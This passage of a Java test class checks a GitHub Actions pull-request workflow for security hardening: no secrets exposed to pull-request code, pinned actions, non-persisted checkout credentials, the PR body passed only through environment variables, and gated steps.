            String names = m.group(1).replaceAll("\\s+", "").toLowerCase(java.util.Locale.ROOT);
            boolean index = e.substring(m.end()).stripLeading().startsWith("[");
            if (index || !EVENT_READS.contains(names.isEmpty() ? "" : names.substring(1))) return "github.event" + names + (index ? "[...]" : "");
        }
        return null;
    }

    // Where the check's reader puts the text at this offset: in a value or in a key, by the path to it; or null.
    private static Place place(Flow f, String text, int at) {
        String mark = "sdlcmark";
        while (text.contains(mark)) mark += "x";
        Object doc;
        try {
            doc = Yaml.parse(text.substring(0, at) + mark + text.substring(at));
        } catch (IllegalArgumentException e) {
            return null;
        }
        return find(doc, List.of(), mark);
    }

    private static Place find(Object node, List<String> path, String mark) {
        if (node instanceof Map<?, ?> m) {
            for (Map.Entry<?, ?> e : m.entrySet()) {
                String key = String.valueOf(e.getKey());
                if (key.contains(mark)) return new Place(with(path, key.replace(mark, "")), true);
                Place in = find(e.getValue(), with(path, key), mark);
                if (in != null) return in;
            }
        } else if (node instanceof List<?> l) {
            for (int i = 0; i < l.size(); i++) {
                Place in = find(l.get(i), with(path, String.valueOf(i)), mark);
                if (in != null) return in;
            }
        } else if (node != null && String.valueOf(node).contains(mark)) {
            return new Place(path, false);
        }
        return null;
    }

    private static List<String> with(List<String> path, String name) {
        List<String> out = new ArrayList<>(path);
        out.add(name);
        return List.copyOf(out);
    }

    // The text of each expression as GitHub reads it, from ${{ to the first }} outside a 'string' (to the end of the text when there is none), over
    // lines and in comments too; and the value of each line if: (with the lines of its block), an expression without braces.
    private static List<int[]> rawExpressions(String text) {
        List<int[]> out = new ArrayList<>();
        for (int start = text.indexOf("${{"); start >= 0; start = text.indexOf("${{", start)) {
            int i = start + 3;
            boolean string = false;
            for (; i < text.length() && (string || !text.startsWith("}}", i)); i++) if (text.charAt(i) == '\'') string = !string;
            out.add(new int[] {start + 3, i});
            start = i;
        }
        String[] lines = text.split("\n", -1);
        for (int n = 0, at = 0; n < lines.length; at += lines[n].length() + 1, n++) {
            Matcher m = IF_LINE.matcher(lines[n]);
            if (!m.matches()) continue;
            int end = at + lines[n].length();
            if (m.group(1).strip().matches("[|>][-+0-9]*(\\s+#.*)?")) {
                for (int k = n + 1; k < lines.length && (lines[k].isBlank() || indent(lines[k]) > indent(lines[n])); k++) end += lines[k].length() + 1;
            }
            out.add(new int[] {at + m.start(1), end});
        }
        return out;
    }

    private static String line(String text, int at) {
        return "line " + (text.substring(0, at).chars().filter(c -> c == '\n').count() + 1);
    }

    private static String lineAt(String text, int at) {
        int start = text.lastIndexOf('\n', at - 1) + 1, end = text.indexOf('\n', at);
        return text.substring(start, end < 0 ? text.length() : end);
    }

    private static boolean noSecrets(Flow f) {
        for (Object j : jobs(f).values()) if (Json.map(j).containsKey("secrets")) return false;
        if (expressionKey(f.doc())) return false;
        boolean fetch = fetchFirst(f);
        for (Str s : strings(f.doc())) {
            for (String e : expressions(s.path(), s.value())) {
                if (fetch && s.path().equals(FETCH_TOKEN) && e.strip().equals("github.token")) continue;
                if (SECRETS.matcher(e).find() || TOKEN.matcher(e).find() || CONTEXT.matcher(LITERAL.matcher(e).replaceAll("''")).find()) return false;
            }
        }
        return true;
    }

    // The report job reads the reviews from the host with the token, so its first step may hold it as GH_TOKEN: only where that step is a script
    // that runs before the checkout, so that nothing of the pull request is on disk while the token is, and nothing else of the job names a token.
    // Its runs-on is left out here: it is the team's, and its labels are names of runners; an expression in it is still read by noSecrets.
    private static boolean fetchFirst(Flow f) {
        List<Map<String, Object>> steps = steps(f, REPORT);
        if (steps.isEmpty() || !steps.get(0).containsKey("run") || steps.get(0).containsKey("uses")) return false;
        boolean checkout = false;
        for (int i = 1; i < steps.size(); i++) checkout |= isAction(steps.get(i).get("uses"), "actions/checkout@");
        if (!checkout) return false;
        Map<String, Object> rest = Json.map(copy(job(f, REPORT)));
        rest.remove("runs-on");
        Map<String, Object> first = Json.map(Json.list(rest.get("steps")).get(0));
        if (first.get("env") instanceof Map<?, ?> env) Json.map(env).remove("GH_TOKEN");
        return !namesToken(rest);
    }

    private static boolean expressionKey(Object node) {
        if (node instanceof Map<?, ?> m) return m.entrySet().stream().anyMatch(e -> String.valueOf(e.getKey()).contains("${{") || expressionKey(e.getValue()));
        return node instanceof List<?> l && l.stream().anyMatch(PrWorkflowTests::expressionKey);
    }

    private static boolean namesToken(Object node) {
        if (node instanceof Map<?, ?> m) {
            for (Map.Entry<?, ?> e : m.entrySet()) if (namesToken(String.valueOf(e.getKey())) || namesToken(e.getValue())) return true;
            return false;
        }
        if (node instanceof List<?> l) return l.stream().anyMatch(PrWorkflowTests::namesToken);
        return node != null && (TOKEN_NAME.matcher(String.valueOf(node)).find() || TOKEN.matcher(String.valueOf(node)).find());
    }

    // The expressions of a value: each ${{ }} in it, or the whole of an if written without one. Each is read twice: to the first }}, and as
    // GitHub reads it, to the first }} outside a 'string' (to the end of the value when there is none).
    private static List<String> expressions(List<String> path, String value) {
        List<String> out = new ArrayList<>();
        Matcher m = EXPRESSION.matcher(value);
        while (m.find()) out.add(m.group(1));
        if (out.isEmpty() && path.get(path.size() - 1).equals("if")) out.add(value);
        for (int start = value.indexOf("${{"); start >= 0; start = value.indexOf("${{", start)) {
            int i = start + 3;
            boolean string = false;
            for (; i < value.length() && (string || !value.startsWith("}}", i)); i++) if (value.charAt(i) == '\'') string = !string;
            out.add(value.substring(start + 3, i));
            start = i;
        }
        return out;
    }

    private static boolean hostFetch(Flow f) {
        List<Map<String, Object>> steps = steps(f, REPORT);
        return !steps.isEmpty() && "true".equals(steps.get(0).get("continue-on-error"))
                && job(f, REPORT).get("permissions") instanceof Map<?, ?> p && "read".equals(p.get("pull-requests"));
    }

    private static boolean testsCheckout(Flow f) {
        List<Map<String, Object>> checkouts = uses(f, TESTS, "actions/checkout@");
        return !checkouts.isEmpty() && checkouts.stream().allMatch(s -> "false".equals(with(s).get("persist-credentials")));
    }

    private static boolean uploadsAlways(Flow f) {
        List<Map<String, Object>> uploads = uses(f, TESTS, "actions/upload-artifact@");
        return !uploads.isEmpty() && uploads.stream().allMatch(s -> String.valueOf(s.get("if")).contains("always()"));
    }

    private static boolean gated(Flow f) {
        List<Map<String, Object>> steps = steps(f, TESTS);
        if (steps.isEmpty()) return false;
        for (Map<String, Object> s : steps) {
            boolean must = s.containsKey("run") || isAction(s.get("uses"), "actions/upload-artifact@");
            if (must && !waits(s.get("if"))) return false;
        }
        return true;
    }

    // The condition holds the wait for SDLC_IMAGE as one of the parts it joins with &&, and joins nothing with || at its top.
    static boolean waits(Object condition) {
        if (condition == null) return false;
        String c = String.valueOf(condition).strip();
        if (c.startsWith("${{") && c.endsWith("}}") && c.indexOf("${{", 3) < 0) c = c.substring(3, c.length() - 2);
        List<String> parts = new ArrayList<>();
        int depth = 0, start = 0;
        char quote = 0;
        for (int i = 0; i < c.length(); i++) {
            char ch = c.charAt(i);
            if (quote != 0) {
                if (ch == quote) quote = 0;
            } else if (ch == '\'' || ch == '"') {
                quote = ch;
            } else if (ch == '(') {
                depth++;
            } else if (ch == ')') {
                depth--;
            } else if (depth == 0 && c.startsWith("||", i)) {
                return false;
            } else if (depth == 0 && c.startsWith("&&", i)) {
                parts.add(c.substring(start, i));
                start = i + 2;
                i++;
            }
        }
        parts.add(c.substring(start));
        return parts.stream().anyMatch(p -> p.replaceAll("\\s+", "").equals(GATE));
    }

    private static boolean pinnedActions(Flow f) {
        List<String> all = new ArrayList<>();
        for (Map.Entry<String, Object> j : jobs(f).entrySet()) {
            if (!(j.getValue() instanceof Map<?, ?> job)) return false;
            Object steps = job.get("steps");
            if (steps != null && !(steps instanceof List<?> l && l.stream().allMatch(s -> s instanceof Map<?, ?>))) return false;
            Object reusable = Json.map(j.getValue()).get("uses");
            if (reusable != null) all.add(String.valueOf(reusable));
            for (Map<String, Object> s : steps(f, j.getKey())) if (s.containsKey("uses")) all.add(String.valueOf(s.get("uses")));
        }
        if (all.isEmpty() || !all.stream().allMatch(u -> PINNED.matcher(u).matches())) return false;
        return f.raw().stream().filter(l -> USES_LINE.matcher(l).matches()).allMatch(l -> VERSION.matcher(l).matches());
    }

    private static boolean bodyThroughEnv(Flow f) {
        for (Str s : strings(f.doc())) {
            List<String> path = s.path();
            if (path.get(path.size() - 1).equals("run") && s.value().contains("${{")) return false;
            if (envValue(path)) continue;
            if (PR_TEXT.matcher(s.value()).find()) return false;
            for (String e : expressions(path, s.value())) if (eventRead(e) != null) return false;
        }
        return true;
    }

    // The SHA-256 of the report job's canonical form: every key but runs-on, keys in order, line ends as \n.
    static String reportDigest(Flow f) {
        Map<String, Object> job = Json.map(copy(job(f, REPORT)));
        job.remove("runs-on");
        try {
            byte[] sum = MessageDigest.getInstance("SHA-256").digest(canonical(job).getBytes(StandardCharsets.UTF_8));
            return HexFormat.of().formatHex(sum);
        } catch (NoSuchAlgorithmException e) {
            throw new IllegalStateException(e);
        }
    }

    static String canonical(Object o) {
        if (o instanceof Map<?, ?> m) {
            Map<String, Object> sorted = new TreeMap<>();
            m.forEach((k, v) -> sorted.put(String.valueOf(k), v));
            List<String> parts = new ArrayList<>();
            sorted.forEach((k, v) -> parts.add(Json.quote(k) + ":" + canonical(v)));
            return "{" + String.join(",", parts) + "}";
        }
        if (o instanceof List<?> l) {
            List<String> parts = new ArrayList<>();
            for (Object v : l) parts.add(canonical(v));
            return "[" + String.join(",", parts) + "]";
        }
        return o == null ? "null" : Json.quote(String.valueOf(o).replace("\r\n", "\n").replace('\r', '\n'));
    }

    // Every string of the document with its path, list items as their index: /jobs/report/steps/3/env/SDLC_PR_BODY.
    private static List<Str> strings(Object doc) {
        List<Str> out = new ArrayList<>();
        strings(doc, List.of(), out);
        return out;
    }

    private static void strings(Object node, List<String> path, List<Str> out) {
        if (node instanceof Map<?, ?> m) for (Map.Entry<?, ?> e : m.entrySet()) strings(e.getValue(), with(path, String.valueOf(e.getKey())), out);
        else if (node instanceof List<?> l) for (int i = 0; i < l.size(); i++) strings(l.get(i), with(path, String.valueOf(i)), out);
        else if (node != null) out.add(new Str(path, String.valueOf(node)));
    }

    private static Map<String, Object> jobs(Flow f) {
        return Json.map(f.doc().get("jobs"));
    }

    private static Map<String, Object> job(Flow f, String name) {
        return Json.map(jobs(f).get(name));
    }

    private static List<Map<String, Object>> steps(Flow f, String job) {
        List<Map<String, Object>> out = new ArrayList<>();
        for (Object s : Json.list(job(f, job).get("steps"))) out.add(Json.map(s));
        return out;
    }

    private static List<Map<String, Object>> uses(Flow f, String job, String action) {
        return steps(f, job).stream().filter(s -> isAction(s.get("uses"), action)).toList();
    }

    // Whether uses names this action (owner/repository@), in any letter case of its owner and repository, as GitHub finds the action.
    static boolean isAction(Object uses, String action) {
        return uses != null && String.valueOf(uses).regionMatches(true, 0, action, 0, action.length());
    }

    // The first step of the job that uses the action; with null, the step that runs the tool.
    private static Map<String, Object> step(Flow f, String job, String action) {
        for (Map<String, Object> s : steps(f, job)) {
            if (action == null ? String.valueOf(s.getOrDefault("run", "")).contains("docker run") : isAction(s.get("uses"), action)) return s;
        }
        throw new IllegalStateException("no such step in " + job);
    }

    private static Map<String, Object> with(Map<String, Object> step) {
        Object w = step.get("with");
        if (!(w instanceof Map<?, ?>)) throw new IllegalStateException("the step has no with");
        return Json.map(w);
    }

    private static Map<String, Object> env(Map<String, Object> step) {
        Object e = step.get("env");
        if (!(e instanceof Map<?, ?>)) throw new IllegalStateException("the step has no env");
        return Json.map(e);
    }

    private static Object copy(Object o) {
        if (o instanceof Map<?, ?> m) {
            Map<String, Object> c = new LinkedHashMap<>();
            m.forEach((k, v) -> c.put(String.valueOf(k), copy(v)));
            return c;
        }
        if (o instanceof List<?> l) {
            List<Object> c = new ArrayList<>();
            for (Object v : l) c.add(copy(v));
            return c;
        }
        return o;
    }
}
